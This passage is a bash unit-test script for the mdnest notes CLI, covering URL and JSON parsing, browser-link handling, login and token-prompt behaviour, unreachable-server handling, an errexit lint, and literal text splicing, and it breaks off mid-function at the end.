#!/usr/bin/env bash
#
# mdnest CLI unit tests — pure functions, no network, no Docker
# ─────────────────────────────────────────────────────────────
# Fast (<1s) checks of the CLI's pure helpers, run TWICE: once with the real
# python3 parser, and once with python3/jq force-disabled to exercise the
# pure-bash/awk fallbacks. This is the cheap guard that catches the class of
# regression that broke the CLI on a fresh machine (a hard python3 dependency
# with no fallback), without needing a running server.
#
# Sourced via the CLI's MDNEST_LIB test hook, so it runs the ACTUAL functions
# shipped in ./mdnest — not copies.
#
# Usage:  tests/cli-unit.sh
# Exit:   0 if every check passes, 1 otherwise.

set -uo pipefail
REPO_ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
# These checks compare exact text. Some run the CLI in a pseudo-terminal,
# where it would add colour; run_color_suite covers the colour.
export NO_COLOR=1

PASS=0; FAIL=0
green() { printf '\033[32m%s\033[0m' "$1"; }
red()   { printf '\033[31m%s\033[0m' "$1"; }
ok()  { PASS=$((PASS+1)); printf '  %s %s\n' "$(green PASS)" "$1"; }
bad() { FAIL=$((FAIL+1)); printf '  %s %s\n' "$(red FAIL)" "$1"; printf '         %s\n' "$2"; }
eq()  { if [ "$2" = "$3" ]; then ok "$1"; else bad "$1" "expected [$2] got [$3]"; fi; }

# Load the real CLI functions without dispatching a command. The CLI runs under
# `set -e`, and sourcing it applies that to this shell too — which would abort
# the run at the first check that deliberately exercises a failure path. Turn it
# back off; each check asserts on the status it captured.
MDNEST_LIB=1 source "$REPO_ROOT/mdnest"
set +e

# A representative /api/config body: latestRelease.version ("3.11.1") comes
# BEFORE the top-level version ("9.9.9-test"), so a naive grep|head picks the
# WRONG one. The parser MUST return the top-level value.
CONFIG_JSON='{"authMode":"single","commit":"abc1234","latestRelease":{"name":"v3.11.1","notes":"has {braces} and \"quotes\"","version":"3.11.1"},"serverAlias":"my-srv","version":"9.9.9-test"}'

run_suite() {
  local mode="$1"
  echo "── $mode ──"
  eq "urlencode: spaces"            "19%20Jun%202026.md"        "$(urlencode '19 Jun 2026.md')"
  eq "urlencode: keeps slashes"     "a/b%20c.md"                "$(urlencode 'a/b c.md')"
  eq "urlencode: reserved & = ?"    "x%26y%3Dz%3Fq"             "$(urlencode 'x&y=z?q')"
  eq "urldecode: spaces"            "19 Jun 2026.md"            "$(urldecode '19%20Jun%202026.md')"
  eq "urldecode: round-trip"        "a/b c&d=e.md"              "$(urldecode "$(urlencode 'a/b c&d=e.md')")"
  eq "urldecode: utf-8 ellipsis"    "note….md"                 "$(urldecode 'note%E2%80%A6.md')"
  eq "json: top-level version"      "9.9.9-test"                "$(printf '%s' "$CONFIG_JSON" | json_top_string version)"
  eq "json: commit"                 "abc1234"                   "$(printf '%s' "$CONFIG_JSON" | json_top_string commit)"
  eq "json: serverAlias"            "my-srv"                    "$(printf '%s' "$CONFIG_JSON" | json_top_string serverAlias)"
  eq "json: missing field is empty" ""                          "$(printf '%s' "$CONFIG_JSON" | json_top_string nope)"
  run_browser_link_checks
  run_error_text_checks
}

# ── error text (T-102) ──────────────────────────────────────────────────────
# A server error is printed as a sentence, and a refused namespace that is not
# in the person's list is named as missing. MDNEST_RAW_ERRORS=1 keeps the raw
# answer for scripts.
run_error_text_checks() {
  local NS='["engineering","marketing"]'
  eq "error: missing namespace named" \
     "Error (403): no namespace called notes that you can open. You have: engineering, marketing." \
     "$(api_error_text 403 '{"error":"access denied"}' notes "$NS")"
  eq "error: no namespaces at all" \
     "Error (403): no namespace called notes that you can open. You have none yet; ask an admin for access." \
     "$(api_error_text 403 '{"error":"access denied"}' notes '[]')"
  eq "error: namespace exists, real denial" \
     "Error (403): access denied." \
     "$(api_error_text 403 '{"error":"access denied"}' marketing "$NS")"
  eq "error: json message as a sentence" \
     "Error (404): note not found." \
     "$(api_error_text 404 '{"error":"note not found"}' marketing "$NS")"
  eq "error: plain body kept" \
     "Error (502): bad gateway." \
     "$(api_error_text 502 'bad gateway' '' '')"
  eq "error: raw on request" \
     'Error (403): {"error":"access denied"}' \
     "$(MDNEST_RAW_ERRORS=1 api_error_text 403 '{"error":"access denied"}' notes "$NS")"
  eq "append: done line" "Added to engineering/log.md" "$(append_done_text engineering log.md)"
}

# ── browser links ───────────────────────────────────────────────────────────
# A link copied from the address bar (https://host/#ns/path.md) is read as a
# note on the saved server with the same origin. parse_path exits on a refusal,
# so each call runs in a subshell that prints what it parsed; HOME is a
# throwaway with two saved servers.
bl_parse() {  # bl_parse <home> <link>: "alias|ns|path" or "rc=N" + stderr
  ( HOME="$1"; CONFIG_DIR="$1/.config/mdnest"; SERVERS_DIR="$CONFIG_DIR/servers"
    DEFAULT_FILE="$CONFIG_DIR/default"; LEGACY_CONFIG="$CONFIG_DIR/config"; MDNEST_URL=""
    parse_path "$2"; printf '%s|%s|%s' "$CURRENT_ALIAS" "$PARSED_NS" "$PARSED_PATH" ) 2>&1 || echo "rc=$?"
}

run_browser_link_checks() {
  local h; h=$(mktemp -d "${TMPDIR:-/tmp}/mdnest-bl.XXXXXX")
  mkdir -p "$h/.config/mdnest/servers"
  printf 'url=http://localhost:3838/\ntoken=t\n' > "$h/.config/mdnest/servers/local"
  printf 'url=https://Notes.Example.com\ntoken=t\n' > "$h/.config/mdnest/servers/pub"
  printf 'url=https://notes.example.com:443/\ntoken=t\n' > "$h/.config/mdnest/servers/zpub"
  printf 'pub' > "$h/.config/mdnest/default"
  local before; before=$(find "$h" -type f | wc -l | tr -d ' ')

  eq "browser link: port + encoded space" "local|demo|Slides/a b.md" \
     "$(bl_parse "$h" 'http://localhost:3838/#demo/Slides/a%20b.md')"
  eq "browser link: no slash before #, host case, heading dropped" "local|demo|x.md" \
     "$(bl_parse "$h" 'http://LOCALHOST:3838#demo/x.md#Setup')"
  eq "browser link: default port, base path, query, #/ prefix" "pub|team|Specs/api.md" \
     "$(bl_parse "$h" 'https://notes.example.com:443/base/?x=1#/team/Specs/api.md')"
  eq "browser link: encoded # ? % and non-ASCII" "pub|t m|a#b?c%d…é.md" \
     "$(bl_parse "$h" 'https://notes.example.com/#t%20m/a%23b%3Fc%25d%E2%80%A6%C3%A9.md')"
  eq "browser link: a chat route reads the chat note" "pub|ns|Chats/room.md" \
     "$(bl_parse "$h" 'https://notes.example.com/#!chats/ns/Chats/room.md')"
  eq "browser link: no hash means the server alone" "pub||" \
     "$(bl_parse "$h" 'https://notes.example.com/')"
  local out
  out=$(bl_parse "$h" 'https://notes.example.com/#!board/ns/a.md')
  eq "browser link: task board refused" "1" "${out##*rc=}"
  out=$(bl_parse "$h" 'https://notes.example.com/#!stickies')
  eq "browser link: stickies refused" "1" "${out##*rc=}"
  out=$(bl_parse "$h" 'https://notes.example.com:8443/#ns/a.md')
  eq "browser link: other port is another server (exit 1)" "1" "${out##*rc=}"
  out=$(bl_parse "$h" 'http://notes.example.com/#ns/a.md')
  eq "browser link: other scheme is another server (exit 1)" "1" "${out##*rc=}"
  out=$(bl_parse "$h" 'https://other.example.com/base/#ns/a.md')
  eq "browser link: unknown origin message" \
     "No server registered for https://other.example.com. Run: mdnest login https://other.example.com mdnest_yourtoken" \
     "${out%%$'\n'rc=*}"
  if no_angle_brackets "$out"; then ok "browser link: suggested command is pasteable"; else bad "browser link: suggested command is pasteable" "$out"; fi
  eq "browser link: nothing written" "$before" "$(find "$h" -type f | wc -l | tr -d ' ')"
  # approval_chat_ref takes the same forms, decoded like parse_path.
  eq "approval chat: browser link" "ns/Chats/my room.md" \
     "$( HOME="$h"; SERVERS_DIR="$h/.config/mdnest/servers"; DEFAULT_FILE="$h/.config/mdnest/default"
         APPROVAL_SERVER=pub approval_chat_ref 'https://notes.example.com/#!chats/ns/Chats/my%20room.md')"
  eq "approval chat: browser link on another server is dropped" "" \
     "$( HOME="$h"; SERVERS_DIR="$h/.config/mdnest/servers"; DEFAULT_FILE="$h/.config/mdnest/default"
         APPROVAL_SERVER=local approval_chat_ref 'https://notes.example.com/#ns/a.md')"
  eq "approval chat: mdnest:// is decoded" "ns/my room.md" \
     "$(APPROVAL_SERVER=box approval_chat_ref 'mdnest://@box/ns/my%20room.md')"
  rm -rf "$h"
}

# ── list rendering ──────────────────────────────────────────────────────────
# `mdnest list <namespace>` used to print the raw API JSON, which is unreadable
# for a namespace of any size (issue #87). These pin the tree rendering: it is
# awk-only by design, so it must produce byte-identical output on every machine
# — no python3/jq tier to disagree with. The names below are written the way the
# Go API actually encodes them: \u0026 for &, \u003c/\u003e for <>, \" for a
# quote — so the string decoder is covered too, not just the layout.
TREE_JSON='{"name":"root","type":"folder","children":[{"name":"docs","type":"folder","path":"docs","children":[{"name":"a \u0026 b \u003cx\u003e.md","type":"file","path":"docs/a \u0026 b \u003cx\u003e.md"},{"name":"deep","type":"folder","path":"docs/deep","children":[{"name":"q\"uote.md","type":"file","path":"docs/deep/q\"uote.md"}]}]},{"name":"empty","type":"folder","path":"empty"},{"name":"top.md","type":"file","path":"top.md"}]}'

run_list_suite() {
  echo "── $1 ──"
  local want got

  want='ns
├── docs/
│   ├── a & b <x>.md
│   └── deep/
│       └── q"uote.md
├── empty/
└── top.md

3 folders, 3 files'
  eq "tree: whole namespace" "$want" "$(format_tree "$TREE_JSON" ns)"

  want='ns/docs
├── a & b <x>.md
└── deep/
    └── q"uote.md

1 folder, 2 files'
  eq "tree: scoped to a subfolder" "$want" "$(format_tree "$TREE_JSON" ns/docs docs)"

  eq "tree: scoped to a file"  "ns/top.md"    "$(format_tree "$TREE_JSON" ns/top.md top.md)"
  eq "tree: empty folder"      "ns/empty
  (empty)"                                    "$(format_tree "$TREE_JSON" ns/empty empty)"

  got="$(format_tree "$TREE_JSON" ns/nope nope 2>/dev/null)"; local rc=$?
  eq "tree: missing path fails"    "3"  "$rc"
  eq "tree: missing path is quiet" ""   "$got"
  eq "tree: missing path explains itself" "Error: path not found in namespace: nope" \
     "$(format_tree "$TREE_JSON" ns/nope nope 2>&1 >/dev/null)"

  eq "namespaces: one per line" "one
two & three" "$(format_namespaces '["one","two & three"]')"
}

# ── login argument handling ─────────────────────────────────────────────────
# Four bugs were reported together against v4.1.1, all in `mdnest login`:
#   * an unreachable server was reported as "this server has no SERVER_ALIAS
#     configured" — a claim about an mdnest.conf we never read;
#   * the recovery hint was rebuilt from the raw positionals, so it preserved
#     the user's bad argument and silently dropped the token;
#   * the hint's placeholder was `@<name>`, and `<name>` is a shell
#     redirection, so pasting the suggested fix errored in zsh and bash;
#   * a non-URL was written to disk anyway with only a warning, and on a fresh
#     machine became the DEFAULT server — aiming every later command at it.
# The e2e checks run the real CLI as a subprocess against a throwaway HOME, so
# they also pin that a rejected login leaves nothing behind. No network needed:
# the unreachable case points at a closed port on localhost.
LOGIN_RC=0
LOGIN_HOME=""
LOGIN_OUT=""
# Runs the real CLI and leaves its combined output in $LOGIN_OUT, its status in
# $LOGIN_RC, and its throwaway config dir in $LOGIN_HOME. Deliberately NOT via
# command substitution: that runs in a subshell, so the HOME and status it set
# would be lost and every assertion on them would pass vacuously.
login_run() {
  LOGIN_HOME="$(mktemp -d "$SHIM_DIR/home.XXXXXX")"
  LOGIN_RC=0
  LOGIN_OUT="$(HOME="$LOGIN_HOME" "$REPO_ROOT/mdnest" login "$@" 2>&1)" || LOGIN_RC=$?
}
# Every command we print for the user to RUN must be pasteable as-is. Angle
# brackets are the trap: the shell reads them as redirections.
no_angle_brackets() {
  case "$1" in *'<'*|*'>'*) return 1 ;; *) return 0 ;; esac
}
saved_files() { find "$LOGIN_HOME" -type f 2>/dev/null | wc -l | tr -d ' '; }

run_login_suite() {
  echo "── login argument handling ──"
  local out

  eq "valid_url: https"          "0" "$(valid_url 'https://x.example.com'; echo $?)"
  eq "valid_url: http"           "0" "$(valid_url 'http://x.example.com'; echo $?)"
  eq "valid_url: bare word"      "1" "$(valid_url 'pnest'; echo $?)"
  eq "valid_url: scheme only"    "1" "$(valid_url 'https://'; echo $?)"
  eq "valid_url: no scheme"      "1" "$(valid_url 'x.example.com'; echo $?)"
  eq "curl_reason: DNS"          "the host name could not be resolved (DNS)" "$(curl_reason 6)"
  eq "curl_reason: refused"      "the connection was refused"               "$(curl_reason 7)"
  eq "curl_reason: unknown code" "curl exited 99"                           "$(curl_reason 99)"
  eq "parse_server_alias"        "my-srv" "$(parse_server_alias "$CONFIG_JSON")"
  eq "parse_server_alias: none"  ""       "$(parse_server_alias '{"version":"1.0.0"}')"

  # Alias without its '@' — the hint must name the same server AND keep the
  # token, so it works verbatim.
  login_run pnest https://pnest.example.com mdnest_abc123; out="$LOGIN_OUT"
  eq "login: missing @ fails"   "1" "$LOGIN_RC"
  eq "login: missing @ saves nothing" "0" "$(saved_files)"
  case "$out" in
    *"mdnest login @pnest https://pnest.example.com mdnest_abc123"*)
      ok "login: missing-@ hint is runnable verbatim" ;;
    *) bad "login: missing-@ hint is runnable verbatim" "got [$out]" ;;
  esac
  if no_angle_brackets "$out"; then ok "login: missing-@ hint is paste-safe"
  else bad "login: missing-@ hint is paste-safe" "angle brackets in [$out]"; fi

  # A non-URL must never reach the config directory.
  login_run @tmptest aaa bbb; out="$LOGIN_OUT"
  eq "login: non-URL fails"        "1" "$LOGIN_RC"
  eq "login: non-URL saves nothing" "0" "$(saved_files)"
  if no_angle_brackets "$out"; then ok "login: non-URL hint is paste-safe"
  else bad "login: non-URL hint is paste-safe" "angle brackets in [$out]"; fi

  # Unreachable server: say we couldn't reach it, and say NOTHING about the
  # server's SERVER_ALIAS — we never got to look at it. Mentioning that knob at
  # all is what sent people off to edit and rebuild a blameless server.
  login_run http://127.0.0.1:1 mdnest_tok; out="$LOGIN_OUT"
  eq "login: unreachable fails" "1" "$LOGIN_RC"
  eq "login: unreachable saves nothing" "0" "$(saved_files)"
  case "$out" in
    *"couldn't reach"*) ok "login: unreachable says so" ;;
    *) bad "login: unreachable says so" "got [$out]" ;;
  esac
  case "$out" in
    *SERVER_ALIAS*) bad "login: unreachable doesn't blame the server's config" "got [$out]" ;;
    *) ok "login: unreachable doesn't blame the server's config" ;;
  esac
  if no_angle_brackets "$out"; then ok "login: unreachable hint is paste-safe"
  else bad "login: unreachable hint is paste-safe" "angle brackets in [$out]"; fi

  # A stray extra positional is rejected, not ignored.
  login_run @tmptest https://x.example.com mdnest_tok extra; out="$LOGIN_OUT"
  eq "login: extra arg fails"        "1" "$LOGIN_RC"
  eq "login: extra arg saves nothing" "0" "$(saved_files)"
  case "$out" in
    *"too many arguments"*) ok "login: extra arg says which form is right" ;;
    *) bad "login: extra arg says which form is right" "got [$out]" ;;
  esac
}

# ── login with no token: the terminal prompt ────────────────────────────────
# `mdnest login @alias url` with no token asks for it on /dev/tty without
# echoing, so it never lands in shell history. Driven on a real pty by
# tests/pty-drive.py, against a closed loopback port: the CLI cannot check the
# token there, so it saves it with the old "will retry" warning, which is what
# lets the saved file be inspected with no server at all. The alias prompt and
# a rejected token need a server and live in tests/cli-login-update.sh.
run_login_prompt_suite() {
  echo "── login: token prompt ──"
  local home out rc tokfile

  # No terminal at all (a script, CI): exactly today's usage + exit 1.
  home="$(mktemp -d "$SHIM_DIR/home.XXXXXX")"
  rc=0
  out="$(HOME="$home" MDNEST_TTY="$SHIM_DIR/no-such-tty" "$REPO_ROOT/mdnest" login @t http://127.0.0.1:1 2>&1 </dev/null)" || rc=$?
  eq "login prompt: no terminal exits 1" "1" "$rc"
  case "$out" in *Usage:*) ok "login prompt: no terminal prints usage" ;;
    *) bad "login prompt: no terminal prints usage" "got [$out]" ;; esac
  eq "login prompt: no terminal saves nothing" "0" "$(find "$home" -type f | wc -l | tr -d ' ')"

  if ! command -v python3 >/dev/null 2>&1; then
    echo "  (python3 not present: skipping the pty checks)"
    return 0
  fi

  # A terminal and a token: prompt shown, token not echoed, token saved.
  home="$(mktemp -d "$SHIM_DIR/home.XXXXXX")"
  rc=0
  out="$(HOME="$home" PTY_PROMPTS="Token (not shown): " PTY_ANSWERS="mdnest_secret123" \
    python3 "$REPO_ROOT/tests/pty-drive.py" -- "$REPO_ROOT/mdnest" login @t http://127.0.0.1:1 2>&1)" || rc=$?
  eq "login prompt: exits 0 with a token" "0" "$rc"
  case "$out" in *"Token (not shown): "*) ok "login prompt: asks for the token" ;;
    *) bad "login prompt: asks for the token" "got [$out]" ;; esac
  case "$out" in *"API Tokens"*) ok "login prompt: says where to create one" ;;
    *) bad "login prompt: says where to create one" "got [$out]" ;; esac
  case "$out" in *mdnest_secret123*|*PTY-ECHO-STILL-ON*) bad "login prompt: token is not echoed" "got [$out]" ;;
    *) ok "login prompt: token is not echoed" ;; esac
  tokfile="$home/.config/mdnest/servers/t"
  eq "login prompt: token saved" "token=mdnest_secret123" "$(grep '^token=' "$tokfile" 2>/dev/null)"
  eq "login prompt: url saved" "url=http://127.0.0.1:1" "$(grep '^url=' "$tokfile" 2>/dev/null)"

  # An empty answer saves nothing.
  home="$(mktemp -d "$SHIM_DIR/home.XXXXXX")"
  rc=0
  out="$(HOME="$home" PTY_PROMPTS="Token (not shown): " PTY_ANSWERS="" \
    python3 "$REPO_ROOT/tests/pty-drive.py" -- "$REPO_ROOT/mdnest" login @t http://127.0.0.1:1 2>&1)" || rc=$?
  eq "login prompt: empty token exits 1" "1" "$rc"
  eq "login prompt: empty token saves nothing" "0" "$(find "$home" -type f | wc -l | tr -d ' ')"

  # A token on the command line never prompts, even with a terminal.
  home="$(mktemp -d "$SHIM_DIR/home.XXXXXX")"
  rc=0
  out="$(HOME="$home" PTY_PROMPTS="" python3 "$REPO_ROOT/tests/pty-drive.py" -- \
    "$REPO_ROOT/mdnest" login @t http://127.0.0.1:1 mdnest_cli 2>&1)" || rc=$?
  case "$out" in *"Token (not shown)"*) bad "login prompt: a given token is not asked for" "got [$out]" ;;
    *) ok "login prompt: a given token is not asked for" ;; esac
  eq "login prompt: given token saved" "token=mdnest_cli" "$(grep '^token=' "$home/.config/mdnest/servers/t" 2>/dev/null)"
}

# ── unreachable servers must degrade, not kill the script ───────────────────
# `mdnest servers` printed the table header, then exited with curl's own 28 and
# nothing else, whenever ANY registered server was unreachable. The cause is a
# shell trap rather than a networking one: the CLI runs under `set -e`, and a
# plain `cfg=$(curl ...)` assignment takes the command substitution's exit
# status — so the script died mid-loop, before the first row, and every branch
# written for this exact case (the `unreachable (DNS|refused|timeout|TLS)`
# labels, the "works in your browser?" hint, api()'s three error messages) was
# unreachable code. Because the server list is globbed alphabetically, one dead
# server also hid every healthy server sorting after it.
#
# Both fixtures point at closed ports on loopback: connection-refused is
# instant, needs no network, and triggers the identical failure path a timeout
# does — the bug fires on any non-zero curl status, not on a particular one.
srv_home() {  # srv_home <alias>=<url> ...
  local home; home="$(mktemp -d "$SHIM_DIR/srv.XXXXXX")"
  mkdir -p "$home/.config/mdnest/servers"
  local pair
  for pair in "$@"; do
    printf 'url=%s\ntoken=mdnest_tok\n' "${pair#*=}" > "$home/.config/mdnest/servers/${pair%%=*}"
  done
  printf '%s' "$home"
}

run_unreachable_suite() {
  echo "── unreachable servers ──"
  local home out rc

  home="$(srv_home aa-dead=http://127.0.0.1:1 zz-later=http://127.0.0.1:2)"
  echo aa-dead > "$home/.config/mdnest/default"
  rc=0; out="$(HOME="$home" "$REPO_ROOT/mdnest" servers 2>&1)" || rc=$?

  # The headline symptom: a command that only reports status leaked curl's exit
  # code. Anything non-zero here means the script died inside the loop again.
  eq "servers: unreachable server still exits 0" "0" "$rc"

  # One row per registered server. Counting rows is what pins the "alphabetical
  # glob hid the healthy servers" half of the bug — asserting only on aa-dead
  # would still pass with zz-later silently dropped.
  eq "servers: prints a row per registered server" "2" \
     "$(printf '%s\n' "$out" | grep -c '^  @')"
  case "$out" in
    *"@aa-dead"*)  ok "servers: names the dead server" ;;
    *) bad "servers: names the dead server" "got [$out]" ;;
  esac
  case "$out" in
    *"@zz-later"*) ok "servers: a dead server doesn't hide the ones after it" ;;
    *) bad "servers: a dead server doesn't hide the ones after it" "got [$out]" ;;
  esac

  # The label and the hint are the handling that used to be dead code.
  case "$out" in
    *"unreachable ("*) ok "servers: labels why it's unreachable" ;;
    *) bad "servers: labels why it's unreachable" "got [$out]" ;;
  esac
  case "$out" in
    *"unreachable (curl 0)"*)
      bad "servers: label carries the real curl code" "reported curl 0 — a stray 'curl_rc=\$?' is overwriting it" ;;
    *) ok "servers: label carries the real curl code" ;;
  esac
  case "$out" in
    *"working in your browser"*) ok "servers: prints the recovery hint" ;;
    *) bad "servers: prints the recovery hint" "got [$out]" ;;
  esac

  # -v adds a namespace probe with the same shape; it must not reintroduce the
  # abort when the probe itself fails.
  rc=0; out="$(HOME="$home" "$REPO_ROOT/mdnest" servers -v 2>&1)" || rc=$?
  eq "servers -v: unreachable server still exits 0" "0" "$rc"
  eq "servers -v: prints a row per registered server" "2" \
     "$(printf '%s\n' "$out" | grep -c '^  @')"

  # api() had the same unguarded assignment, so every read/write against an
  # unreachable server printed nothing at all and exited with curl's code.
  rc=0; out="$(HOME="$home" "$REPO_ROOT/mdnest" read @aa-dead/ns/x.md 2>&1)" || rc=$?
  eq "read: unreachable exits 1, not curl's code" "1" "$rc"
  case "$out" in
    *"connection refused"*) ok "read: unreachable says why" ;;
    *) bad "read: unreachable says why" "got [$out]" ;;
  esac
}

# ── errexit lint: the class of bug that produced this release ───────────────
# `set -e` plus a PLAIN assignment from a command substitution is a silent
# script-killer: the assignment takes the substitution's exit status, so the
# script dies on that line and everything written below it — including the
# error handling for exactly that case — never runs. It bit the CLI in five
# places at once (v4.3.2), each one leaving handling that had been written,
# reviewed, and never executed.
#
# The behavioural suites above are the real guard; this is the cheap mechanical
# one that catches a NEW site the moment it's added, in any command, without
# anyone having to think of the failing path. It is scoped to `mdnest` on
# purpose: that is the script downloaded onto other people's machines, where a
# silent death is invisible. (`mdnest-server` runs on the operator's own box
# and still has unguarded sites — a separate audit, not a silent gap.)
#
# `local x=$(...)` is deliberately exempt. `local` is a builtin, so the
# assignment's status is the builtin's own and errexit does not fire. That was
# verified against bash, not assumed, which is why the CLI is full of them.
ERREXIT_LINT='
{ line[NR] = $0 }
END {
  for (n = 1; n <= NR; n++) {
    s = line[n]
    if (s ~ /^[[:space:]]*(local|declare|export|readonly|typeset)[[:space:]]/) continue
    if (s !~ /^[[:space:]]*[A-Za-z_][A-Za-z0-9_]*=\$\(/) continue
    # $((...)) is ARITHMETIC expansion, not command substitution: the
    # assignment carries its own status (0), so `c=$((c + 1))` is safe and
    # must not be reported. Only ((expr)) and `let` as bare COMMANDS return 1
    # on a zero result, and neither is this shape.
    if (s ~ /^[[:space:]]*[A-Za-z_][A-Za-z0-9_]*=\$\(\(/) continue
    if (s ~ /\)[[:space:]]*(\|\||&&)/) continue          # x=$(...) || x=""
    if (s ~ /\|\|[[:space:]]*(true|echo|:)[^)]*\)/) continue  # $(cmd || true)

    var = s; sub(/^[[:space:]]*/, "", var); sub(/=\$\(.*/, "", var)

    # A statement that does not close on its own line continues — via a
    # trailing backslash or an open quote. Rather than balance parentheses
    # (the awk-fallback blocks are full of them, inside strings), look ahead
    # for this variable name’s own guard, which is unambiguous.
    if (s ~ /\)[[:space:]]*$/) { bad(n, s); continue }
    guarded = 0
    for (i = n + 1; i <= NR && i <= n + 60; i++) {
      if (line[i] ~ ("\\|\\|[[:space:]]*(" var "=|true|:|return)")) { guarded = 1; break }
      if (line[i] ~ /^[[:space:]]*[A-Za-z_][A-Za-z0-9_]*=\$\(/) break
    }
    if (!guarded) bad(n, s)
  }
}
function bad(n, s) { printf "  %s:%d: %s\n", FILENAME, n, s }
'

# ── literal splicing (`mdnest edit`) ────────────────────────────────────────
# `edit` replaces an exact string inside a note. The whole point is that the
# needle and the replacement are BYTE-LITERAL: a note is arbitrary markdown, so
# a regex tool would read `.`/`*`/`[` in the needle and expand `&`/`\1` in the
# replacement, corrupting exactly the code fences and shell snippets people
# keep in notes. These are the checks that would catch that, and they run in
# every parser pass because the implementation is pure bash and must not grow
# a python3/jq/sed tier.
# create, write and append: a given "" is an empty note. A script passing an
# empty variable used to hang on an open stdin, or to store whatever was on it.
# No argument at all still reads a pipe.
run_content_suite() {
  echo "── note content: "" is empty, - and no argument read stdin ──"
  # What the command would send, or "refused". api() is stubbed; %s|x keeps
  # the difference between an empty body and no call.
  sent() {
    local cmd="$1"; shift
    (
      set +u
      require_server() { :; }
      parse_path() { PARSED_NS=ns; PARSED_PATH=a.md; }
      warn_if_default_alias() { :; }
      api() { printf '%s %s|' "$1" "$3" >&3; }
      "$cmd" ns/a.md "$@" 3>&1 >/dev/null 2>&1
    ) || printf 'refused'
  }
  local cmd m
  for cmd in cmd_create:POST cmd_write:PUT cmd_append:PATCH; do
    m="${cmd#*:}"; cmd="${cmd%:*}"
    eq "$cmd: \"\" is empty content, stdin is not read" "$m |"      "$(printf 'piped' | sent "$cmd" "")"
    eq "$cmd: - reads stdin"                             "$m piped|" "$(printf 'piped' | sent "$cmd" -)"
    eq "$cmd: - with nothing on stdin is refused"        "refused"   "$(printf '' | sent "$cmd" -)"
    eq "$cmd: no content argument reads a pipe"          "$m piped|" "$(printf 'piped' | sent "$cmd")"
    eq "$cmd: no content and an empty pipe is refused"   "refused"   "$(printf '' | sent "$cmd")"
    eq "$cmd: a literal is sent as it is"                "$m text|"  "$(printf 'piped' | sent "$cmd" text)"
  done

  # The server refuses to empty a note that has text unless the request says
  # allow-empty=1. Only a literal "" may ask for that.
  asks_empty() {
    (
      set +u
      require_server() { :; }
      parse_path() { PARSED_NS=ns; PARSED_PATH=a.md; }
      warn_if_default_alias() { :; }
      api() { case "$2" in *'&allow-empty=1'*) printf yes >&3 ;; *) printf no >&3 ;; esac; }
      load_default() { :; }
      "$@" 3>&1 >/dev/null 2>&1
    ) || printf 'refused'
  }
  eq "write \"\" asks the server to empty the note"    "yes"     "$(asks_empty cmd_write ns/a.md "")"
  eq "write text does not"                             "no"      "$(asks_empty cmd_write ns/a.md text)"
  eq "write - does not"                                "no"      "$(printf 'piped' | asks_empty cmd_write ns/a.md -)"
  eq "write with only line breaks does not"            "no"      "$(asks_empty cmd_write ns/a.md $'\n\n')"
  eq "note write \"\" asks the same"                    "yes"     "$(asks_empty cmd_note_legacy write ns a.md "")"
  eq "note write text does not"                        "no"      "$(asks_empty cmd_note_legacy write ns a.md text)"
}

run_splice_suite() {
  echo "── literal splicing (edit) ──"
  local h="# Log
alpha
beta
alpha"

  eq "count: unique"            "1"  "$(count_literal "$h" "beta")"
  eq "count: repeated"          "2"  "$(count_literal "$h" "alpha")"
  eq "count: absent"            "0"  "$(count_literal "$h" "zeta")"
  eq "count: whole haystack"    "1"  "$(count_literal "abc" "abc")"
  eq "count: empty needle is 0" "0"  "$(count_literal "$h" "")"
  # Non-overlapping, the same way JS split() counts — so the number the error
  # message quotes matches the number replace_all actually changes.
  eq "count: non-overlapping"   "2"  "$(count_literal "aaaa" "aa")"
  eq "count: multi-line needle" "1"  "$(count_literal "$h" "alpha
beta")"

  eq "first: replaces once" "# Log
gamma
beta
alpha" "$(replace_first_literal "$h" "alpha" "gamma")"
  eq "first: absent needle is a no-op" "$h" "$(replace_first_literal "$h" "zeta" "x")"
  eq "all: replaces every one" "# Log
gamma
beta
gamma" "$(replace_all_literal "$h" "alpha" "gamma")"

  # The corruption class this exists to prevent. `$&` and `$1` are what
  # String.replace / sed would expand; `.` `*` `[` are what a regex would match
  # on. All six must survive verbatim in BOTH directions.
  eq "literal: \$ in replacement stays literal" \
     "cost: a\$& b\$1" "$(replace_first_literal "cost: X" "X" 'a$& b$1')"
  eq "literal: regex chars in replacement stay literal" \
     "re: .*[a-z]+" "$(replace_first_literal "re: X" "X" '.*[a-z]+')"
  eq "literal: regex chars in NEEDLE match literally" \
     "found" "$(replace_first_literal 'a.*[x]b' 'a.*[x]b' 'found')"
  eq "literal: a needle of dots does not match arbitrary text" \
     "abc" "$(replace_first_literal "abc" "..." "MATCHED")"
  eq "literal: backslashes survive" \
     'C:\\tmp\\n' "$(replace_first_literal "P" "P" 'C:\\tmp\\n')"
  eq "literal: a code fence survives" \
     '```mermaid' "$(replace_first_literal "P" "P" '```mermaid')"

  # Deleting a string is an edit with an empty replacement, not a special case.
  eq "empty replacement deletes" "# Log

beta
alpha" "$(replace_first_literal "$h" "alpha" "")"

  # note_etag parses the header block curl dumps. Case-insensitive name and a
  # trailing CR are both what a real server sends.
  local hf; hf="$(mktemp "${TMPDIR:-/tmp}/mdnest-hdr.XXXXXX")"
  printf 'HTTP/1.1 200 OK\r\nContent-Type: text/markdown\r\nETag: "abc123"\r\n\r\n' > "$hf"
  eq "note_etag: reads the value, strips CR" '"abc123"' "$(note_etag "$hf")"
  printf 'HTTP/1.1 200 OK\r\netag: "low"\r\n\r\n' > "$hf"
  eq "note_etag: case-insensitive header name" '"low"' "$(note_etag "$hf")"
  printf 'HTTP/1.1 200 OK\r\nContent-Type: text/markdown\r\n\r\n' > "$hf"
  eq "note_etag: absent is empty (write unguarded, not refused)" "" "$(note_etag "$hf")"
  rm -f "$hf"
}

# move/copy/download helpers (GH-114). json_str builds the /api/transfer body
# from user paths, so a quote or backslash in a name must not break the JSON;
# disposition_filename decides where a download lands, so a server-chosen name
# must never carry a folder part. Both are pure bash: run once per tier.
run_transfer_suite() {
  echo "-- transfer helpers ($1)"
  local backup_error
  backup_error="$(
    MDNEST_URL=http://example.invalid; MDNEST_TOKEN=test
    response="$(mktemp)" || exit 1
    curl() {
      local target=""
      while [ $# -gt 0 ]; do
        if [ "$1" = -o ]; then target="$2"; shift; fi
        shift
      done
      printf '%s' '{"error":"That file is not a pages backup (.tar.gz)."}' > "$target"
      printf '400'
    }
    page_curl POST /pages/import "$response" 2>&1
    rc=$?; rm -f "$response"; exit "$rc"
  )" || true
